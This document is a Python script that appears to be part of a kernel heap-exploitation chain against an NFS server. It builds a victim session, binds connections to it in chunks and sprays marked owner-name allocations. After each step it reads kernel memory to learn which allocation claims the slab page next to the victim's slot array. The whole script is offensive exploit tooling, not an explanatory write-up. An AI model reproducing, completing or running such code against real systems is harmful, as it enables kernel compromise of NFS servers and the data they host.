#!/usr/bin/env python3
"""g64_trace -- one victim, sample slot_page+1 class after each allocation
step, so we learn WHICH allocation claims page+1.

Steps: create, bind chunks [1,7,24,96] (conns), name chunks [8,56].
Env: TF_G64_FILL, TF_G64_PRE_CONN.
"""
import json
import os
import resource
import struct
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2] if len(sys.argv) > 2 else 2049)
os.environ.setdefault("TF_KC", "1")
BOOT_ID = os.environ.get("BOOT_ID", "tr%d" % int(time.time()))
JSONL = os.environ.get("TF_LIVE_JSONL", "/tmp/%s.jsonl" % BOOT_ID)
os.environ["TF_LIVE_JSONL"] = JSONL
os.environ["BOOT_ID"] = BOOT_ID
sys.argv = ["g64t", HOST, str(PORT), "probe"]
FILL = int(os.environ.get("TF_G64_FILL", "512"))
PRE_CONN = int(os.environ.get("TF_G64_PRE_CONN", "128"))
TAG = 0x4E4D0000

import tf2_s1_harness as H                                   # noqa: E402
Z, C2, KCX = H.Z, H.C2, H.KCX
try:
    KCX.dm_hi = max(hi for lo, hi, off in H.SEGS
                    if 0xffff800000000000 <= lo < 0xffffc00000000000
                    and hi - lo <= 0x800000000)
except ValueError:
    pass


def q(m, o):
    return struct.unpack_from("<Q", m, o)[0]


def klass(pg):
    try:
        p = KCX.page(pg)
    except ValueError:
        return "unmapped"
    if not p:
        return "unmapped"
    inu, ob = p.get("inuse"), p.get("objects")
    if inu == 0 and ob == 0:
        return "free/pt"
    return {42: "k96", 64: "k64", 32: "k128", 21: "k192", 16: "k256",
            8: "k512", 4: "k1k", 2: "k2k", 1: "k4k", 512: "k8",
            256: "k16", 128: "k32"}.get(ob, "obj%d" % (ob,))


def sample(sid, label, sl=None, slots=None, names=()):
    if sl is None:
        sl = KCX.sess(sid)
        if sl is None:
            H.rec("tr", step=label, why="sess not found")
            return None, None
        slots = [KCX.q(sl + 176 + 8 * i) for i in range(42)]
    pages = sorted({a & ~0xFFF for a in slots})
    out = []
    for pg in pages:
        after = pg + 0x1000
        kk = klass(after)
        try:
            mem = KCX.read(after, 0x1000)
        except ValueError:
            out.append(dict(pg=hex(pg), after=kk, unmapped=True))
            continue
        # conn chunks and session structs in the after page
        cch = [o for o in range(0, 0xFC0, 0x40) if C2.is_conn(mem, o)]
        sess = []
        for o in range(0, 0x1000 - 0x200, 0x100):
            if o + 0x200 > 0x1000:
                break
            raw = mem[o:o + 0x200]
            if raw[0x38:0x48].strip(b"\0"):
                sls = [q(raw, 0xb0 + 8 * j) for j in range(42)]
                if all(KCX.canon(x) for x in sls):
                    sess.append((o, raw[0x38:0x48].hex()[:24],
                                 q(raw, 0x98), q(raw, 0xa0)))
        marks = []
        for mk in names:
            b = struct.pack("<I", mk & 0xFFFFFFFF)
            p = mem.find(b)
            if p >= 0:
                marks.append((p, hex(mk)))
        refs = []
        for i in range(0, 0x1000 - 8, 8):
            w = q(mem, i)
            if KCX.canon(w):
                try:
                    raw = KCX.read(w, 0x40)
                except (ValueError, OSError):
                    continue
                c = C2.is_conn(raw, 0)
                if c:
                    refs.append((i, w, c["xp"], c["ses"]))
        d = dict(pg=hex(pg), after=kk, nz=sum(1 for b in mem if b),
                 conn_chunks=len(cch), conn_offs=[o for o in cch[:6]],
                 sessions=[(o, s[:16], hex(nx), hex(pv)) for o, s, nx, pv in sess],
                 marks=[(o, m) for o, m in marks[:6]],
                 n_refs=len(refs),
                 refs=[(o, hex(w), hex(xp)) for o, w, xp, _ in refs[:6]])
        out.append(d)
    H.rec("tr", step=label, pages=out)
    print("  [%s] " % label + " | ".join(
        "%s after=%s connch=%d sess=%d nrefs=%d nz=%d" %
        (p["pg"], p["after"], p["conn_chunks"], len(p["sessions"]),
         p["n_refs"], p["nz"]) for p in out), flush=True)
    return sl, slots


def main():
    try:
        resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
    except (ValueError, OSError):
        pass
    p = Z.make_params(HOST, PORT, victim_slots=42, vehicle_slots=42,
                      nfsd_threads=256, temp_conn_cap=20,
                      maxresp_cached=Z.MAXRESP_CACHED, min_pairs=8,
                      discovery_marks=48)
    ch = H.TF2Chain(p, log=H.log, fill=FILL, sacrifice=True, guard=True)
    H.install_mark_cred(ch)
    ch.p0()
    ch.fill96(why="trace")
    nsock = Z.Transport(HOST, PORT, ch.stats, "trname")
    pre = [Z.Transport(HOST, PORT, ch.stats, "tr%02d" % i)
           for i in range(PRE_CONN)]
    H.log("connected %d transports" % len(pre))
    sid, cached, reqs = ch.new_slot_session(Z.MAXRESP_CACHED, 42, "trvictim")
    H.log("victim %s cached=%d reqs=%d" % (sid.hex(), cached, reqs))
    sl = None
    slots = None
    t0 = time.time()
    sl, slots = sample(sid, "create", sl, slots)
    print("first sample %.1fs" % (time.time() - t0), flush=True)
    names = []
    total = 0
    for chunk in (1, 7, 24, 96):
        n = 0
        for c in pre[total:total + chunk]:
            try:
                st, body, _f = c.call(
                    Z.compound(b"", [Z.p32(Z.OP_BIND_CONN) + sid + Z.p32(1)
                                     + Z.p32(0)]), label="trbind")
                ops = Z.walk(body)[1]
                if st == Z.E_OK and ops and not ops[0][1]:
                    n += 1
                    ch.socks.append(c)
            except Exception:                            # noqa: BLE001
                pass
        total += n
        sl, slots = sample(sid, "conn%d" % total, sl, slots, names)
    for chunk in (8, 56):
        for i in range(chunk):
            mk = TAG + len(names)
            H.xid(nsock, H.owner_name(mk, ()), label="trname")
            names.append(mk)
        sl, slots = sample(sid, "name%d" % len(names), sl, slots, names)
    H.rec("tr", step="done", seconds=round(time.time() - t0, 1))
    return 0


if __name__ == "__main__":
    sys.exit(main())
